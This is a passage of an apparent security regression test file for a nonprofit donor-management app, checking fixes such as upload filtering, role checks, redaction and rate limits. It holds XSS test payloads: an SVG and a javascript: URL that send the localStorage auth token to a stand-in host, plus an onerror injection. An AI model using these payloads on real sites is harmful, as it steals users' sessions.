// battery: solo — it measures time: a known and an unknown sign-in take the same time, within 250 ms.
// tests/security.test.js — SECURE-1. THE HOLES A HOSTILE REVIEWER FOUND, KEPT SHUT.
//
// One section per fix, in the order they were fixed (worst first). Every
// section was run against main before its fix and went red there; the PR
// lists which assertion failed on main and why.
//
//   §1  No SVG is stored, and every stored file is served as an image only
//       (nosniff + a sandbox CSP), so a logo cannot run script on our domain.
//   §2  Forcing the notification retry (it runs over EVERY org) is a super
//       admin's, never an org admin's.
//   §3  A donor's name merged into email HTML is text, not markup.
//   §4  Staff cannot take the whole org's data, and cannot delete a gift or a
//       grant someone else entered. The person who entered it still can.
//   §5  A server whose database is not on this machine will not start without
//       a real signing secret.
//   §6  The no-login cancel link expires, and a staff reset token is stored
//       only as its hash (the stored value is not itself a working token).
//   §7  Invite links and import previews have their own rate limits.
//   §8  A large request body is read only for someone signed in.
//   §9  Every API answer carries nosniff, Referrer-Policy, HSTS and a
//       frame-ancestors policy; a CORS preflight is cached.
//   §10 A stored website is http(s) or nothing; never javascript:.
//   §19 FIX-57 · Open as support: read-only on the server, in one org only,
//       logged in the org's Activity; the org's off switch blocks it; a change
//       after the second confirm works and is Steward support's.
//
// SECURE-2 (2026-10-29) adds, each run red against main first:
//   §11 No donor or staff details, token or body in a log line or a Sentry
//       event: a second server is booted with its output captured and Sentry
//       pointed at a local sink, then driven through a failed sign-in, an
//       import, a gift and a thrown error carrying planted values.
//   §12 Sign-up and password reset answer the same way whether or not the
//       address has an account; the Mailchimp webhook secret is compared in
//       constant time.
//   §13 A partly sent campaign says "Sent to N of M · K not sent" with its
//       reasons, a campaign where nothing went says "Not sent", and every
//       surface says the same (the truth check, mailCampaigns).
//   §14 Inputs: a form refuses an email that is not one (with a "did you
//       mean"), stores a phone in one format, an import keeps a bad email and
//       flags it; every text field has a cap; and no list route in the route
//       inventory answers more than 500 rows on a 25,000-person org.
//   §15 Two-factor: turning it off takes an admin, is audit-logged and emails
//       the person; a required org opens nothing until it is set up; a
//       recovery code works once.
//   §16 Idle sign-out: an org's idle minutes (15 to 480) end a session with
//       no activity for that long, on the server.
//   §17 A sign-in from a browser this person has not used before sends them
//       one email; their first ever sign-in and a known browser send none.
//   §18 Every export writes one audit row (who, what, how many rows), admins
//       find it under Exports, and a staff export of more than 1,000 people
//       is refused until an admin allows it in Settings.
//
// Standard scratch stack (tests/README.md). Fixtures are the suite's own org.

const crypto = require("crypto");
const path = require("path");
const { spawnSync, spawn } = require("child_process");
const http = require("http");
const net = require("net");
const bcrypt = require("bcryptjs");
const { ok, summary, login, api, q, BASE, BILLING_MOCK_PORT, browserLegOrSkip } = require("./helpers");
const fs = require("fs");

const ORG = "org_secure1";
const HOME = "org_secure1_home", SUPER = "u_secure1_super", SUPER_EMAIL = "jonas@secure1-home.example.org";
const ADMIN = "u_secure1_admin", STAFF = "u_secure1_staff";
const ADMIN_EMAIL = "admin@secure1.example.org", STAFF_EMAIL = "staff@secure1.example.org";
const DONOR = "d_secure1";
const { testNow, civilDay } = require("./clock");
const TODAY = civilDay();

const PNG_1x1 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
const EVIL_SVG = Buffer.from(`<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>fetch("//x.invalid/?"+localStorage.npe_token)</script></svg>`).toString("base64");

async function fixtures() {
  for (const t of ["password_reset_tokens"]) await q(`DELETE FROM ${t} WHERE user_id IN ($1,$2)`, [ADMIN, STAFF]).catch(() => {});
  // Every table that carries an org_id, discovered, twice over (children first
  // the second time round); append-only audit rows simply stay.
  const tables = (await q(`SELECT table_name FROM information_schema.columns WHERE column_name='org_id' AND table_schema='public'`)).map(r => r.table_name);
  for (const o of [ORG, HOME]) {
    for (let pass = 0; pass < 2; pass++)
      for (const t of tables) await q(`DELETE FROM "${t}" WHERE org_id=$1`, [o]).catch(() => {});
    await q(`DELETE FROM orgs WHERE id=$1`, [o]).catch(() => {});
    if ((await q(`SELECT 1 FROM orgs WHERE id=$1`, [o])).length) {
      // A row we could not remove (append-only audit): keep the org, reset its users.
      await q(`DELETE FROM users WHERE org_id=$1`, [o]).catch(() => {});
    }
  }
  await q(`INSERT INTO orgs (id,name,org_slug,onboarding_complete,subscription_status,plan) VALUES ($1,'Secure One Food Pantry','secure-one-pantry',1,'trialing','team')
           ON CONFLICT (id) DO UPDATE SET website=NULL, subscription_status='trialing', plan='team'`, [ORG]);
  const hash = bcrypt.hashSync("loadtest1234", 10);
  await q(`INSERT INTO users (id,org_id,email,password_hash,name,role) VALUES ($1,$2,$3,$4,'Renata Okafor','admin')`, [ADMIN, ORG, ADMIN_EMAIL, hash]);
  await q(`INSERT INTO users (id,org_id,email,password_hash,name,role) VALUES ($1,$2,$3,$4,'Dale Whitcombe','staff')`, [STAFF, ORG, STAFF_EMAIL, hash]);
  await q(`INSERT INTO donors (id,org_id,name,email,stage,total_giving,created_by,created_by_name) VALUES ($1,$2,'Imelda Vance','imelda.vance@example.org','active',0,'system:test','test')`, [DONOR, ORG]);
  // §11: Steward's own org and its super-admin, with a donor of its own.
  await q(`INSERT INTO orgs (id,name,org_slug,onboarding_complete,subscription_status,plan) VALUES ($1,'Secure One Home','secure-one-home',1,'trialing','team')
           ON CONFLICT (id) DO NOTHING`, [HOME]);
  await q(`INSERT INTO users (id,org_id,email,password_hash,name,role,is_super_admin) VALUES ($1,$2,$3,$4,'Jonas Pell','admin',true)`, [SUPER, HOME, SUPER_EMAIL, hash]);
  await q(`INSERT INTO donors (id,org_id,name,stage,total_giving,created_by,created_by_name) VALUES ('d_secure1_home',$1,'Homer Quill','active',0,'system:test','test')`, [HOME]);
}

// §17's browser leg: signed out, as somebody reading that email on another device is, the link asks for a sign-in and then
// opens Settings, Your preferences, Sign-in, where the password and the other browsers are.
async function secureLinkLeg(known, emailed) {
  const APP = process.env.APP_URL || "http://localhost:4173";
  const PW = path.join(process.env.PLAYWRIGHT_DIR || (process.env.HOME + "/steward-qa"), "node_modules", "playwright");
  let why = null;
  try { require(PW); } catch { why = "Playwright not found (set PLAYWRIGHT_DIR)"; }
  if (!why && !(await fetch(APP).then(r => r.ok, () => false))) why = `no client preview at ${APP}`;
  if (browserLegOrSkip(why, "(§17 the emailed link)")) return;
  const browser = await require(PW).chromium.launch();
  try {
    for (const at of new Set([emailed, ...known])) {
      const page = await browser.newPage();
      await page.goto(APP + at, { waitUntil: "domcontentloaded", timeout: 60000 });
      const first = await page.waitForSelector('input[type="password"], [data-testid="not-found"]', { timeout: 20000 }).catch(() => null);
      const asked = !!first && (await first.evaluate(n => n.tagName)) === "INPUT";
      let landed = "", shown = false;
      if (asked) {
        await page.fill('input[type="email"]', STAFF_EMAIL);
        await page.fill('input[type="password"]', "loadtest1234");
        await page.press('input[type="password"]', "Enter");
        shown = await page.getByText("Where you're signed in").first().waitFor({ timeout: 20000 }).then(() => true, () => false);
        landed = await page.evaluate(() => location.pathname + location.search);
      }
      ok(`${at.split("?")[0]} asks for a sign-in, then opens the Sign-in settings`,
        asked && shown && landed.startsWith("/app/settings?") && /subtab=signin/.test(landed), { asked, shown, landed });
      await page.close();
    }
  } finally { await browser.close(); }
}

(async () => {
  await fixtures();
  const admin = await login(ADMIN_EMAIL);
  const staff = await login(STAFF_EMAIL);

  console.log("\n§1 · no SVG, and stored files are served as images only");
  {
    const svg = await api("POST", "/pictures/upload", staff, { image: `data:image/svg+xml;base64,${EVIL_SVG}` });
    ok("an SVG upload is refused (400)", svg.status === 400, { status: svg.status, body: svg.body });
    const brand = await api("PUT", "/orgs/branding", admin, { logoData: `data:image/svg+xml;base64,${EVIL_SVG}` });
    ok("an SVG org logo is refused (400)", brand.status === 400, { status: brand.status, body: brand.body });
    const png = await api("POST", "/pictures/upload", staff, { image: `data:image/png;base64,${PNG_1x1}` });
    ok("a PNG upload is still taken", png.status === 200 && /^\/portal-assets\//.test(png.body.url || ""), png.body);
    if (png.body && png.body.url) {
      const r = await fetch(BASE + png.body.url, { headers: { Authorization: "Bearer " + staff } });
      ok("a stored file is served with nosniff", r.headers.get("x-content-type-options") === "nosniff", r.headers.get("x-content-type-options"));
      ok("…and with a sandbox CSP, so opened on its own nothing in it runs",
        /sandbox/.test(r.headers.get("content-security-policy") || "") && /default-src 'none'/.test(r.headers.get("content-security-policy") || ""),
        r.headers.get("content-security-policy"));
    }
  }

  console.log("\n§2 · the all-org notification retry is a super admin's");
  {
    const r = await api("POST", "/admin/notifications/retry", admin, { force: true });
    ok("an org admin forcing the all-org retry is refused (403)", r.status === 403, { status: r.status, body: r.body });
  }

  console.log("\n§3 · a donor's name in email HTML is text");
  {
    const T = await import(path.join(__dirname, "..", "shared", "emailTemplates.js"));
    const evil = `<img src=x onerror="alert(1)">`;
    const html = T.renderMergeFields("<p>Dear {{first_name}},</p><p>{{donor_name}}</p>", { first_name: evil, donor_name: evil + " Vance" });
    ok("no markup from a merged name reaches the HTML", !/<img/i.test(html) && /&lt;img/.test(html), html);
    const subj = T.renderMergeFields("Thank you, {{first_name}}", { first_name: "Ana & Luis" }, { text: true });
    ok("a subject (text) is filled as typed", subj === "Thank you, Ana & Luis", subj);
  }

  console.log("\n§4 · staff can't take everything or delete what someone else entered");
  {
    const ex = await api("GET", "/org/export", staff);
    ok("staff whole-org JSON export is refused (403)", ex.status === 403, { status: ex.status });
    const exA = await api("GET", "/org/export", admin);
    ok("an admin still exports", exA.status === 200, { status: exA.status });

    const gA = await api("POST", `/donors/${DONOR}/gifts`, admin, { amount: 125, date: TODAY, type: "one-time" });
    const giftByAdmin = gA.body && (gA.body.id || (gA.body.gift && gA.body.gift.id));
    ok("(fixture) the admin enters a gift", !!giftByAdmin, gA.body);
    const del = await api("DELETE", `/gifts/${giftByAdmin}`, staff);
    ok("staff deleting a gift an admin entered is refused (403)", del.status === 403, { status: del.status, body: del.body });
    const still = await q(`SELECT id FROM gifts WHERE id=$1 AND org_id=$2`, [giftByAdmin, ORG]);
    ok("…and the gift is still there", still.length === 1);

    const gS = await api("POST", `/donors/${DONOR}/gifts`, staff, { amount: 40, date: TODAY, type: "one-time" });
    const giftByStaff = gS.body && (gS.body.id || (gS.body.gift && gS.body.gift.id));
    const delOwn = await api("DELETE", `/gifts/${giftByStaff}`, staff);
    ok("staff may still delete a gift they entered themselves", delOwn.status === 200, { status: delOwn.status, body: delOwn.body });

    const grA = await api("POST", "/grants", admin, { funder: "Lakeshore Community Foundation", amount: 15000, status: "pending" });
    const grantId = grA.body && (grA.body.id || (grA.body.grant && grA.body.grant.id));
    ok("(fixture) the admin enters a grant", !!grantId, grA.body);
    const delG = await api("DELETE", `/grants/${grantId}`, staff);
    ok("staff deleting a grant an admin entered is refused (403)", delG.status === 403, { status: delG.status });
  }

  console.log("\n§5 · no server off this machine starts without a real signing secret");
  {
    const boot = env => spawnSync(process.execPath, ["-e", "require('./server/auth/auth'); process.exit(0)"], {
      cwd: path.join(__dirname, ".."), timeout: 20000, encoding: "utf8",
      env: { PATH: process.env.PATH, DATABASE_URL: "postgresql://app:pw@db.secure1.invalid:5432/steward", ...env },
    });
    const none = boot({});
    ok("no JWT_SECRET, remote database: refuses to start", none.status !== 0, { status: none.status });
    const dev = boot({ JWT_SECRET: "nonprofit_erp_secret_dev" });
    ok("the repo's development secret, remote database: refuses to start", dev.status !== 0, { status: dev.status });
    const good = boot({ JWT_SECRET: crypto.randomBytes(48).toString("base64url") });
    ok("a long random secret starts", good.status === 0, { status: good.status, err: (good.stderr || "").slice(0, 300) });
  }

  console.log("\n§6 · the cancel link expires; a reset token is stored only as its hash");
  {
    const secret = process.env.RECOVERY_SECRET || process.env.JWT_SECRET || "local-test-secret";
    const mk = obj => {
      const payload = Buffer.from(JSON.stringify(obj)).toString("base64url");
      return payload + "." + crypto.createHmac("sha256", secret).update("cancel:" + payload).digest("base64url");
    };
    const old = await fetch(`${BASE}/billing/cancel/${mk({ cancelOrgId: ORG, exp: testNow() - 86400000 })}`);
    ok("an expired cancel link is refused (400)", old.status === 400, old.status);
    const live = await fetch(`${BASE}/billing/cancel/${mk({ cancelOrgId: ORG, exp: testNow() + 86400000 })}`);
    ok("a current cancel link still opens the confirm page", live.status === 200, live.status);

    await api("POST", "/auth/forgot-password", null, { email: STAFF_EMAIL });
    const [row] = await q(`SELECT token FROM password_reset_tokens WHERE user_id=$1 AND used=false ORDER BY expires_at DESC LIMIT 1`, [STAFF]);
    ok("the reset token is stored as a hash", !!row && /^h1:[0-9a-f]{64}$/.test(row.token), row && row.token.slice(0, 6));
    const replay = await api("POST", "/auth/reset-password", null, { token: row ? row.token : "x", password: "hijacked12345" });
    ok("the stored value is not a working reset token", replay.status === 400, { status: replay.status });
  }

  console.log("\n§7 · invite links and import previews have their own limits");
  {
    const enforce = { "x-test-enforce-limits": "1" };
    let firstInvite429 = 0;
    for (let i = 1; i <= 32 && !firstInvite429; i++) {
      const r = await fetch(`${BASE}/auth/invite/${crypto.randomBytes(16).toString("hex")}`, { headers: enforce });
      if (r.status === 429) firstInvite429 = i;
    }
    ok("guessing invite links meets a 429 within 31 tries", firstInvite429 > 0 && firstInvite429 <= 31, firstInvite429);
    let firstImport429 = 0;
    for (let i = 1; i <= 62 && !firstImport429; i++) {
      const r = await fetch(`${BASE}/history-import/preview`, { method: "POST", headers: { ...enforce, "Content-Type": "application/json", Authorization: "Bearer " + staff }, body: "{}" });
      if (r.status === 429) firstImport429 = i;
    }
    ok("import previews meet a 429 within 61 tries", firstImport429 > 0 && firstImport429 <= 61, firstImport429);
  }

  console.log("\n§8 · a large body is read only for someone signed in");
  {
    const big = JSON.stringify({ rows: [{ note: "x".repeat(8 * 1024 * 1024) }] });
    const anon = await fetch(`${BASE}/history-import/preview`, { method: "POST", headers: { "Content-Type": "application/json" }, body: big });
    ok("an 8 MB body with no session is refused before parsing (413)", anon.status === 413, anon.status);
    const signed = await fetch(`${BASE}/history-import/preview`, { method: "POST", headers: { "Content-Type": "application/json", Authorization: "Bearer " + admin }, body: big });
    ok("…and the same body from a signed-in admin is read (not 413)", signed.status !== 413, signed.status);
  }

  console.log("\n§9 · every API answer carries the security headers; preflights are cached");
  {
    const r = await fetch(`${BASE}/health`);
    ok("nosniff", r.headers.get("x-content-type-options") === "nosniff");
    ok("Referrer-Policy", r.headers.get("referrer-policy") === "strict-origin-when-cross-origin", r.headers.get("referrer-policy"));
    ok("HSTS", /max-age=\d{7,}/.test(r.headers.get("strict-transport-security") || ""), r.headers.get("strict-transport-security"));
    ok("frame-ancestors limits who may frame a page", /frame-ancestors 'self'/.test(r.headers.get("content-security-policy") || "") && !/\*/.test(r.headers.get("content-security-policy") || ""), r.headers.get("content-security-policy"));
    ok("no X-Powered-By", !r.headers.get("x-powered-by"));
    const pre = await fetch(`${BASE}/donors`, { method: "OPTIONS", headers: { Origin: "https://www.stewardapp.dev", "Access-Control-Request-Method": "GET", "Access-Control-Request-Headers": "authorization" } });
    ok("a preflight is cached (Access-Control-Max-Age)", Number(pre.headers.get("access-control-max-age")) >= 600, pre.headers.get("access-control-max-age"));
    // DOMAIN-1: the app opens at both addresses. Goes red if either is missing from DEFAULT_CORS_ORIGINS, or a lookalike is let in.
    const allowed = async Origin => (await fetch(`${BASE}/health`, { headers: { Origin } })).headers.get("access-control-allow-origin");
    for (const o of ["https://www.stewardapp.dev", "https://www.stewardgives.com", "https://stewardgives.com"]) ok(`the app may call the API from ${o}`, await allowed(o) === o, await allowed(o));
    ok("…and a lookalike address may not", !(await allowed("https://www.stewardgives.com.example.org")));
  }

  console.log("\n§10 · a stored website is a web address and nothing else");
  {
    const bad = await api("PATCH", `/orgs/${ORG}`, admin, { website: "javascript:fetch('//x.invalid/?'+localStorage.npe_token)" });
    ok("a javascript: website is refused (400)", bad.status === 400, { status: bad.status, body: bad.body });
    const [o] = await q(`SELECT website FROM orgs WHERE id=$1`, [ORG]);
    ok("…and nothing was stored", !o.website || !/^javascript:/i.test(o.website), o.website);
    const good = await api("PATCH", `/orgs/${ORG}`, admin, { website: "secureonepantry.org" });
    const [o2] = await q(`SELECT website FROM orgs WHERE id=$1`, [ORG]);
    ok("a bare domain is kept, as https", good.status === 200 && o2.website === "https://secureonepantry.org", { status: good.status, website: o2.website });
  }

  console.log("\n§11 · no donor details, tokens or bodies in a log line or a Sentry event");
  {
    const PLANT = { name: "Quillon Marchbanks", email: "quillon.marchbanks@planted.example", phone: "(859) 555-0142",
      street: "4417 Tates Creek Road", password: "Pl4nted-Passw0rd-zq", staffEmail: "wrenna.ashgrove@planted.example" };
    // The Sentry sink: every envelope the child sends lands here, raw.
    const envelopes = [];
    const sink = http.createServer((req, res) => { const b = []; req.on("data", c => b.push(c)); req.on("end", () => { envelopes.push(Buffer.concat(b).toString("utf8")); res.end("{}"); }); });
    await new Promise(r => sink.listen(0, "127.0.0.1", r));
    const freePort = () => new Promise(r => { const s = net.createServer(); s.listen(0, () => { const p = s.address().port; s.close(() => r(p)); }); });
    const port = await freePort();
    const CHILD = `http://localhost:${port}`;
    let out = "";
    const child = spawn(process.execPath, ["server.js"], {
      cwd: path.join(__dirname, ".."),
      env: { ...process.env, PORT: String(port), SENTRY_DSN: `http://publickey@127.0.0.1:${sink.address().port}/1`,
        DATABASE_URL: process.env.DATABASE_URL || "postgresql://steward@localhost:5544/steward_loadtest",
        JWT_SECRET: process.env.JWT_SECRET || "local-test-secret", TEST_MODE: "1", DISABLE_BACKGROUND_TICKS: "1", SESSION_CACHE_TTL_MS: "0",
        NODE_ENV: "test", RESEND_API_KEY: process.env.RESEND_API_KEY || "re_dummy_local",
        // Mail from this server goes nowhere: a closed local port, never the sink or a real provider.
        RESEND_BASE_URL: "http://127.0.0.1:9" },
    });
    child.stdout.on("data", d => { out += d; });
    child.stderr.on("data", d => { out += d; });
    let up = false;
    for (let i = 0; i < 120 && !up; i++) { try { up = (await fetch(CHILD + "/health")).ok; } catch { /* booting */ } if (!up) await new Promise(r => setTimeout(r, 500)); }
    ok("the captured server booted", up, out.slice(-400));
    if (!up) { child.kill("SIGTERM"); sink.close(); }
    else {
    const call = (method, p, tok, body) => fetch(CHILD + p, { method, headers: { "Content-Type": "application/json", ...(tok ? { Authorization: "Bearer " + tok } : {}) }, body: body ? JSON.stringify(body) : undefined });
    // A failed sign-in (a planted address and password).
    await call("POST", "/auth/login", null, { email: PLANT.staffEmail, password: PLANT.password });
    await call("POST", "/auth/login", null, { email: ADMIN_EMAIL, password: PLANT.password });
    const lr = await (await call("POST", "/auth/login", null, { email: ADMIN_EMAIL, password: "loadtest1234" })).json();
    const tok = lr.token;
    ok("…and an admin signed in to it", !!tok, lr);
    // An import carrying a whole planted person.
    await call("POST", "/donors/import", tok, { donors: [{ name: PLANT.name, email: PLANT.email, phone: PLANT.phone, address: PLANT.street, city: "Lexington", state: "KY" }] });
    // A gift whose note names them.
    await call("POST", `/donors/${DONOR}/gifts`, tok, { amount: 25, date: TODAY, notes: `In memory of ${PLANT.name}, ${PLANT.street}` });
    // A thrown error whose message carries the shaped values and a token in the URL.
    const thrown = await call("POST", `/admin/debug/sentry-test?mode=route&token=${tok}`, tok, { note: `${PLANT.email} ${PLANT.phone} ${PLANT.street} ${tok}` });
    ok("the thrown error answered 500 with a request id", thrown.status === 500 && /^[A-Za-z0-9_-]{6,}$/.test(thrown.headers.get("x-request-id") || ""), thrown.status);
    for (let i = 0; i < 40 && !envelopes.some(e => /sentry-test/.test(e)); i++) await new Promise(r => setTimeout(r, 250));
    child.kill("SIGTERM");
    await new Promise(r => setTimeout(r, 300));
    sink.close();
    const sentry = envelopes.join("\n");
    ok("Sentry received the thrown error (so this section can see what it would carry)", /sentry-test/.test(sentry), envelopes.length);
    ok("the log line keeps the route and the request id", new RegExp(`\\[500\\] POST /admin/debug/sentry-test rid=${thrown.headers.get("x-request-id")}`).test(out), out.split("\n").filter(l => /\[500\]/.test(l)).slice(0, 2));
    const planted = { ...PLANT, phoneDigits: "555-0142", token: tok, tokenTail: tok.slice(-24) };
    for (const [what, v] of Object.entries(planted)) {
      ok(`no ${what} in the server's log`, !out.includes(v), out.split("\n").filter(l => l.includes(v)).slice(0, 2).map(l => l.slice(0, 200)));
      ok(`no ${what} in the Sentry payload`, !sentry.includes(v), (sentry.match(new RegExp(".{0,80}" + v.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + ".{0,40}")) || [])[0]);
    }
    ok("no request body, cookie or authorization header in the Sentry payload", !/"data":\{"note"|"cookies"|"authorization"/i.test(sentry));
    }
  }

  console.log("\n§12 · sign-up and reset never say whether an address has an account");
  {
    // ONBOARD-4: public signup is closed. The door answers every body the same
    // way (410, the same words), so it cannot say whether an address has an
    // account; what is checked is that it is the same answer and starts nothing.
    const NEW = `new-${crypto.randomBytes(6).toString("hex")}@secure2.example.org`;
    await q(`DELETE FROM close_links WHERE contact_email LIKE '%@secure2.example.org' OR contact_email=$1`, [STAFF_EMAIL]).catch(() => {});
    const signup = email => api("POST", "/public/signup", null, { orgName: "Secure Two Pantry", contactName: "Avery Lund",
      contactEmail: email, estimatedRecords: 300, interval: "monthly", acceptTerms: true });
    const [taken, fresh] = [await signup(STAFF_EMAIL), await signup(NEW)];
    ok("sign-up: an address with an account and a new one get the same answer (the door is closed to both)",
      JSON.stringify([taken.status, taken.body]) === JSON.stringify([fresh.status, fresh.body]) && fresh.status === 410, { taken: taken.body, fresh: fresh.body });
    const links = await q(`SELECT contact_email FROM close_links WHERE contact_email IN ($1,$2)`, [STAFF_EMAIL, NEW]);
    ok("…and no checkout was started for either", links.length === 0, links);

    // FLAKE-1: a pair outside the bar is measured once more, with the reason
    // logged; a real difference between the two paths is there on both tries.
    const timedPair = async (name, bar, a, b) => {
      let x = await a(), y = await b();
      if (Math.abs(x.ms - y.ms) >= bar) {
        console.log(`  ${name}: ${Math.round(x.ms)} against ${Math.round(y.ms)} ms, ${Math.round(Math.abs(x.ms - y.ms))} apart (bar ${bar} ms): the runner or the path? measuring once more`);
        [x, y] = [await a(), await b()];
      }
      return [x, y];
    };
    const forgot = async email => { const t0 = performance.now(); const r = await api("POST", "/auth/forgot-password", null, { email }); return { ...r, ms: performance.now() - t0 }; };
    const [fa, fb] = await timedPair("reset", 250, () => forgot(STAFF_EMAIL), () => forgot("nobody-" + crypto.randomBytes(6).toString("hex") + "@secure2.example.org"));
    ok("reset: the same answer either way", JSON.stringify([fa.status, fa.body]) === JSON.stringify([fb.status, fb.body]), { fa: fa.body, fb: fb.body });
    ok("…in a similar time (within 250 ms)", Math.abs(fa.ms - fb.ms) < 250, { known: fa.ms, unknown: fb.ms });

    const wh = require("../scripts/lib/readSource").splitText("routes/webhooks.js");   // SPLIT-7: its routes live in server/webhooks/
    const mc = wh.slice(wh.indexOf('app.post("/mailchimp/webhook/:secret"'), wh.indexOf('app.post("/mailchimp/webhook/:secret"') + 2500);
    ok("the Mailchimp webhook secret is compared with timingSafeEqual, not matched as a plain string",
      /timingSafeEqual/.test(mc) && !/WHERE webhook_secret=\?/.test(mc), mc.slice(0, 120));
  }

  console.log("\n§13 · a partly sent campaign says so, the same on every surface");
  {
    await q(`DELETE FROM campaign_recipients WHERE org_id=$1`, [ORG]);
    await q(`DELETE FROM campaigns WHERE org_id=$1`, [ORG]);
    // Stubbed sends: five went to the list, three went, one had unsubscribed, one bounced.
    await q(`INSERT INTO campaigns (id,org_id,name,subject,body,status,sent_at,recipient_count) VALUES
      ('cmp_sec2_part',$1,'Spring appeal','Spring','Hello','sent',NOW() - INTERVAL '1 hour',3),
      ('cmp_sec2_none',$1,'Gala invite','Gala','Hello','failed',NOW() - INTERVAL '2 hours',0),
      ('cmp_sec2_all',$1,'Thank-you note','Thanks','Hello','sent',NOW() - INTERVAL '3 hours',2)`, [ORG]);
    const rec = (id, c, n, sent, why) => q(`INSERT INTO campaign_recipients (id,org_id,campaign_id,email,sent_at,failure_reason) VALUES ($1,$2,$3,$4,${sent ? "NOW()" : "NULL"},$5)`,
      [id, ORG, c, `r${n}@secure2.example.org`, why || null]);
    for (let i = 1; i <= 3; i++) await rec(`cr_s2p${i}`, "cmp_sec2_part", i, true);
    await rec("cr_s2p4", "cmp_sec2_part", 4, false, "suppressed: unsubscribed");
    await rec("cr_s2p5", "cmp_sec2_part", 5, false, "bounce: mailbox does not exist");
    await rec("cr_s2n1", "cmp_sec2_none", 6, false, "Resend refused: rate limit");
    await rec("cr_s2n2", "cmp_sec2_none", 7, false, "Resend refused: rate limit");
    await rec("cr_s2a1", "cmp_sec2_all", 8, true); await rec("cr_s2a2", "cmp_sec2_all", 9, true);
    const list = (await api("GET", "/campaigns", admin)).body;
    const d = id => ((Array.isArray(list) ? list : []).find(c => c.id === id) || {}).delivery || {};
    ok("partly sent: \"Sent to 3 of 5 · 2 not sent\"", d("cmp_sec2_part").sentence === "Sent to 3 of 5 · 2 not sent", d("cmp_sec2_part"));
    ok("…with its reasons, counted", JSON.stringify((d("cmp_sec2_part").reasons || []).map(r => r.reason).sort()) === JSON.stringify(["Bounced", "Unsubscribed"]), d("cmp_sec2_part").reasons);
    ok("nothing went: \"Not sent\"", d("cmp_sec2_none").sentence === "Not sent" && d("cmp_sec2_none").state === "not_sent", d("cmp_sec2_none"));
    ok("everything went: \"Sent to 2\"", d("cmp_sec2_all").sentence === "Sent to 2", d("cmp_sec2_all"));
    const { assertSurfacesAgree } = require("./lib/surfacesAgree");
    const others = ["people", "gifts", "thisYear", "vsLastYear", "homeLine", "drift", "groups", "events", "campaigns", "moveReport", "search", "ask", "atlas", "exports", "deleted", "finance"];
    const agree = await assertSurfacesAgree(ORG, { token: admin, soft: true, skip: others, label: "SECURE-2 §13" });
    ok("the truth check: the campaign list, the sent list, Communications and the as-sent page agree with the database", agree.ok, agree.diffs);
  }

  console.log("\n§14 · real emails and phones, field caps, and every list pages");
  {
    const bad = await api("POST", "/donors", staff, { name: "Ottoline Brack", email: "a@b" });
    ok("a donor form refuses \"a@b\" with a sentence", bad.status === 400 && /missing its ending/.test(bad.body.error || ""), bad.body);
    const typo = await api("POST", "/donors", staff, { name: "Ottoline Brack", email: "ottoline gmial.com" });
    ok("…and an address with a space", typo.status === 400, typo.body);
    const hint = await api("PUT", `/donors/${DONOR}`, staff, { name: "Imelda Vance", email: "imelda.vance@gmial.con" });
    const hintFlags = (await api("GET", `/donors/${DONOR}`, staff)).body.contact_flags || [];
    ok("…a real address on a misspelt domain is kept, with the hint (\"did you mean gmail.com?\")",
      hint.status < 300 && hintFlags.some(f => /gmial\.con: did you mean gmail\.com\?/.test(f.sentence || "")), { status: hint.status, hintFlags });
    await api("PUT", `/donors/${DONOR}`, staff, { name: "Imelda Vance", email: "imelda.vance@example.org" });
    const ph = await api("POST", "/donors", staff, { name: "Ottoline Brack", email: "ottoline@brack.example.org", phone: "859.555.0177" });
    const [row] = ph.body && ph.body.id ? await q(`SELECT phone FROM donors WHERE id=$1`, [ph.body.id]) : [{}];
    ok("a phone is stored in one format", ph.status < 300 && row.phone === "(859) 555-0177", { status: ph.status, phone: row.phone });
    const badPhone = await api("PATCH", `/donors/${DONOR}/contact`, staff, { phone: "12345" });
    ok("…a contact edit (the door Tell Steward uses) refuses a number that is not one", badPhone.status === 400 && /not a phone number/.test(badPhone.body.error || ""), badPhone.body);
    const inv = await api("POST", "/auth/invite", admin, { email: "new.person@gmial", role: "staff" });
    ok("an invite refuses an address that is not one", inv.status === 400, inv.body);
    const imp = await api("POST", "/donors/import", admin, { donors: [{ name: "Peregrine Tolliver", email: "peregrine@gmial.com" }] });
    const [pt] = await q(`SELECT id, email FROM donors WHERE org_id=$1 AND name='Peregrine Tolliver'`, [ORG]);
    ok("an import keeps the address as the file has it", imp.status < 300 && pt && pt.email === "peregrine@gmial.com", { status: imp.status, pt });
    const prof = pt ? (await api("GET", `/donors/${pt.id}`, staff)).body : {};
    ok("…and the profile says Check this email, with the hint", (prof.contact_flags || []).some(f => f.label === "Check this email" && /did you mean gmail\.com/.test(f.sentence || "")), prof.contact_flags);

    const long = await api("POST", "/donors", staff, { name: "x".repeat(201) });
    ok("a 201-character name is refused with a plain sentence", long.status === 400 && /The name is too long: 201 characters\. The most is 200\./.test(long.body.error || ""), long.body);
    const notes = await api("PUT", `/donors/${DONOR}`, staff, { name: "Imelda Vance", notes: "n".repeat(20001) });
    ok("…and 20,001 characters of notes", notes.status === 400 && /too long/.test(notes.body.error || ""), notes.body);
    const okNotes = await api("PUT", `/donors/${DONOR}`, staff, { name: "Imelda Vance", notes: "n".repeat(2000) });
    ok("…while 2,000 characters are taken", okNotes.status < 300, okNotes.status);

    // Every list route in the route inventory, on an org of 25,000 people.
    const BIG = "org_secure2_big";
    if (!(await q(`SELECT 1 FROM donors WHERE org_id=$1 LIMIT 1`, [BIG])).length) {
      await q(`INSERT INTO orgs (id,name,org_slug,onboarding_complete,subscription_status,plan) VALUES ($1,'Secure Two Big Pantry','secure-two-big',1,'trialing','team') ON CONFLICT (id) DO NOTHING`, [BIG]);
      await q(`INSERT INTO donors (id,org_id,name,email,stage,total_giving,created_by,created_by_name)
               SELECT 'd_s2big_'||g, $1, 'Person '||g, 'p'||g||'@s2big.example.org', 'active', 50, 'system:test', 'test' FROM generate_series(1,25000) g`, [BIG]);
      await q(`INSERT INTO gifts (id,org_id,donor_id,amount,date,created_by,created_by_name)
               SELECT 'g_s2big_'||g, $1, 'd_s2big_'||g, 50, DATE '2026-01-01' + (g % 280), 'system:test', 'test' FROM generate_series(1,25000) g`, [BIG]);
    }
    // main-fix (15 Nov 2026): 50,000 rows written by SQL and read a second later carry no planner
    // statistics until autovacuum gets to them. Run after tenant-matrix's churn, /donors and
